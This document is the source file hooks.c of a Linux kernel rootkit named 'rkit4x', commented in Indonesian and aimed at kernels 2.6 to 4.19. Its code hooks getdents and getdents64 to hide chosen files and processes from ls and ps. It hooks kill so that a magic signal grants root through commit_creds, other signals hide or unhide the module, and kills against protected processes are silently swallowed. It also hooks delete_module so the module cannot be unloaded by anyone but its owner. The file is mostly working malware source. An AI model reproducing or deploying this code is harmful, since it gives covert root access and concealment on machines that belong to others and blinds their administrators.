/*
 * hooks.c — implementasi syscall palsu era legacy (2.6 –4.19).
 *
 * Dua konvensi (lihat kver.h L4X_OLD_ARGS):
 *   <4.17 : argumen individual — kita dipanggil langsung dengan fd/dirp/count
 *   >=4.17: pt_regs* — kita baca argumen dari struktur itu
 *
 * Logika filter & LPE sama dengan backend modern (diduplikasi agar tiap
 * backend berdiri sendiri).
 */
#include <linux/uaccess.h>
#include <linux/slab.h>
#include <linux/string.h>
#include <linux/ctype.h>
#include <linux/stddef.h>
#include <linux/cred.h>
#include <linux/sched.h>
#include <linux/pid.h>
#include <linux/rcupdate.h>
#include <linux/kallsyms.h>
#include <linux/printk.h>
#include <asm/ptrace.h>
#include "kver.h"
#include "l4x.h"

/* ---------- hasil tersaring (dipakai kedua konvensi) ---------- */

struct __attribute__((packed)) l4x_dirent64 {
	u64               d_ino;
	u64               d_off;
	unsigned short    d_reclen;
	unsigned char     d_type;
	char              d_name[];
};

/* linux_dirent — syscall getdents LAMA (78): nama mulai offset 18, tanpa
 * d_type. BUKTI LAPANGAN (CentOS7/glibc 2.17): ls & ps memanggil
 * getdents(78), BUKAN getdents64 — karenanya KEDUANYA kini di-hook. */
struct __attribute__((packed)) l4x_dirent32 {
	u64               d_ino;
	u64               d_off;
	unsigned short    d_reclen;
	char              d_name[];
};

#define NAME_OFF    offsetof(struct l4x_dirent64, d_name)  /* 19 */
#define NAME_OFF_32 offsetof(struct l4x_dirent32, d_name)  /* 18 */

static bool name_blocked(const char *n, unsigned int max)
{
	unsigned int i, l;

	if (!n || !max)
		return false;
	l = strnlen(n, max);
	if (!l)
		return false;
	if (l4x_is_hidden_name(n))
		return true;
	for (i = 0; i < l; i++)
		if (!isdigit(n[i]))
			return false;
	/* Check PID-based hide */
	if (l4x_is_hidden_pid(n))
		return true;
	/* Check process name via task_struct */
	{
		struct pid *pid_struct = find_get_pid(simple_strtoul(n, NULL, 10));
		if (pid_struct) {
			struct task_struct *task = pid_task(pid_struct, PIDTYPE_PID);
			if (task) {
				char comm[TASK_COMM_LEN];
				get_task_comm(comm, task);
				if (l4x_is_hidden_name(comm)) {
					put_pid(pid_struct);
					return true;
				}
			}
			put_pid(pid_struct);
		}
	}
	return false;
}

static long l4x_filter_result(long ret, char __user *ubuf, unsigned int name_off)
{
	unsigned long pos = 0, out = 0;
	char *kb;

	if (ret <= 0 || ret > (1L << 24))
		return ret;

	kb = kmalloc((size_t)ret, GFP_KERNEL);
	if (!kb)
		return ret;
	if (copy_from_user(kb, ubuf, (unsigned long)ret)) {
		kfree(kb);
		return ret;
	}

	while (pos + name_off < (unsigned long)ret) {
		struct l4x_dirent64 *d = (void *)(kb + pos);
		unsigned int reclen = d->d_reclen;

		if (reclen < name_off + 1 || pos + reclen > (unsigned long)ret)
			break;
		if (!name_blocked((const char *)d + name_off, reclen - name_off)) {
			if (out != pos)
				memmove(kb + out, d, reclen);
			out += reclen;
		}
		pos += reclen;
	}

	if (out != (unsigned long)ret && copy_to_user(ubuf, kb, out) == 0)
		ret = out;

	kfree(kb);
	return ret;
}

/* ---------- LPE (dipakai kedua konvensi) ---------- */

typedef struct task_struct *(*l4x_pkc_t)(struct task_struct *);
typedef void               (*l4x_cc_t)(struct task_struct *);

static bool l4x_try_lpe(void)
{
	static l4x_pkc_t f_pkc;
	static l4x_cc_t  f_cc;

	if (!f_pkc || !f_cc) {
		f_pkc = (l4x_pkc_t)kallsyms_lookup_name("prepare_kernel_cred");
		f_cc  = (l4x_cc_t)kallsyms_lookup_name("commit_creds");
	}
	if (f_pkc && f_cc) {
		f_cc(f_pkc(NULL));
		pr_info("l4x: root diberikan ke pid %d\n", (int)current->pid);
		return true;
	}
	pr_warn("l4x: commit_creds tak ditemukan\n");
	return false;
}

/* ---------- guard: telan kill ke comm terlindungi tanpa key ---------- */

/* true = pid adalah comm terlindungi (dan sistem masih RUNNING) */
static bool l4x_guard_target(int pid)
{
	struct task_struct *t;
	struct pid *kp;
	bool g = false;

	if (pid <= 0 || !l4x_system_running())
		return false;
	rcu_read_lock();
	kp = find_get_pid(pid);             /* ter-export di 4.18 (dipakai
					    * name_blocked juga) */
	t = kp ? pid_task(kp, PIDTYPE_PID) : NULL;
	if (t)
		g = l4x_is_guarded_comm(t->comm);
	if (kp)
		put_pid(kp);
	rcu_read_unlock();
	return g;
}

/* blokir kill bila: bukan owner, caller BUKAN comm terlindungi (proses
 * terlindungi tetap boleh kelola anaknya sendiri), target terlindungi */
static bool l4x_guard_block(int pid)
{
	if (l4x_owner() || l4x_is_guarded_comm(current->comm))
		return false;
	return l4x_guard_target(pid);
}

/* Sinyal kontrol modul: hanya owner (sudah auth key) yang boleh.
 * Non-owner: diteruskan ke init — pid1 mengabaikan sinyal tanpa handler
 * (stealth, persis seperti saat modul belum termuat). */
static bool l4x_sig_blocked(int sig)
{
	return (sig == L4X_MODHIDE_SIG || sig == L4X_MODSHOW_SIG) &&
	       !l4x_owner();
}

/* ---------- entry sesuai konvensi ---------- */

#if L4X_OLD_ARGS
/* ============ kernel2.6 –4.16 : argumen individual ============ */

long l4x_sys_getdents64(unsigned int fd, char __user *dirp, unsigned int count)
{
	long ret = l4x_call_orig_getdents64(fd, dirp, count);

	return l4x_filter_result(ret, dirp, NAME_OFF);
}

long l4x_sys_getdents(unsigned int fd, char __user *dirp, unsigned int count)
{
	long ret = l4x_call_orig_getdents(fd, dirp, count);

	return l4x_filter_result(ret, dirp, NAME_OFF_32);
}

long l4x_sys_kill(int pid, int sig)
{
	if (sig == L4X_LPE_SIG && l4x_try_lpe())
		return 0;                    /* tidak jalankan kill asli */
	if (sig == L4X_MODHIDE_SIG) {
		if (l4x_sig_blocked(sig))
			return l4x_call_orig_kill(pid, sig);
		if (l4x_modhide_hide())
			pr_warn("l4x: modhide gagal (fitur tak aktif?)\n");
		return 0;
	}
	if (sig == L4X_MODSHOW_SIG) {
		if (l4x_sig_blocked(sig))
			return l4x_call_orig_kill(pid, sig);
		if (l4x_modhide_show())
			pr_warn("l4x: modshow gagal (fitur tak aktif?)\n");
		return 0;
	}
	if (l4x_guard_block(pid))
		return 0;                    /* telan — proses terlindungi */
	return l4x_call_orig_kill(pid, sig);
}

long l4x_sys_delete_module(const char __user *name, unsigned int flags)
{
	char b[64];

	if (name && strncpy_from_user(b, name, sizeof(b)) > 0 &&
	    !strcmp(b, "rkit4x")) {
		if (!l4x_owner())
			return -ENOENT;      /* stealth: modul tak dikenal */
		/* Owner: unhook entry ini dulu -> EBUSY. Alasan: orig
		 * delete_module membebaskan modul, sehingga wrapper (kode di
		 * dalam modul) TAK BOLEH mengeksekusi apa pun sesudah orig.
		 * Panggilan ulang masuk jalur original yang sudah bersih. */
		l4x_hooks_unhook_delmod();
		return -EBUSY;
	}
	return l4x_call_orig_delete_module(name, flags);
}

#else
/* ============ kernel4.17 –4.19 : pt_regs ============ */

long l4x_sys_getdents64(const struct pt_regs *regs)
{
	long ret = l4x_call_orig_getdents64(regs);

	return l4x_filter_result(ret, (char __user *)regs->si, NAME_OFF);
}

long l4x_sys_getdents(const struct pt_regs *regs)
{
	long ret = l4x_call_orig_getdents(regs);

	return l4x_filter_result(ret, (char __user *)regs->si, NAME_OFF_32);
}

long l4x_sys_kill(const struct pt_regs *regs)
{
	int pid = (int)regs->di, sig = (int)regs->si;

	if (sig == L4X_LPE_SIG && l4x_try_lpe())
		return 0;
	if (sig == L4X_MODHIDE_SIG) {
		if (l4x_sig_blocked(sig))
			return l4x_call_orig_kill(regs);
		if (l4x_modhide_hide())
			pr_warn("l4x: modhide gagal (fitur tak aktif?)\n");
		return 0;
	}
	if (sig == L4X_MODSHOW_SIG) {
		if (l4x_sig_blocked(sig))
			return l4x_call_orig_kill(regs);
		if (l4x_modhide_show())
			pr_warn("l4x: modshow gagal (fitur tak aktif?)\n");
		return 0;
	}
	if (l4x_guard_block(pid))
		return 0;                    /* telan — proses terlindungi */
	return l4x_call_orig_kill(regs);
}

long l4x_sys_delete_module(const struct pt_regs *regs)
{
	char b[64];
	const char __user *name = (const char __user *)regs->di;

	if (name && strncpy_from_user(b, name, sizeof(b)) > 0 &&
	    !strcmp(b, "rkit4x")) {
		if (!l4x_owner())
			return -ENOENT;      /* stealth: modul tak dikenal */
		/* Owner: unhook entry ini dulu -> EBUSY. Alasan: orig
		 * delete_module membebaskan modul, sehingga wrapper (kode di
		 * dalam modul) TAK BOLEH mengeksekusi apa pun sesudah orig.
		 * Panggilan ulang masuk jalur original yang sudah bersih. */
		l4x_hooks_unhook_delmod();
		return -EBUSY;
	}
	return l4x_call_orig_delete_module(regs);
}

#endif /* L4X_OLD_ARGS */
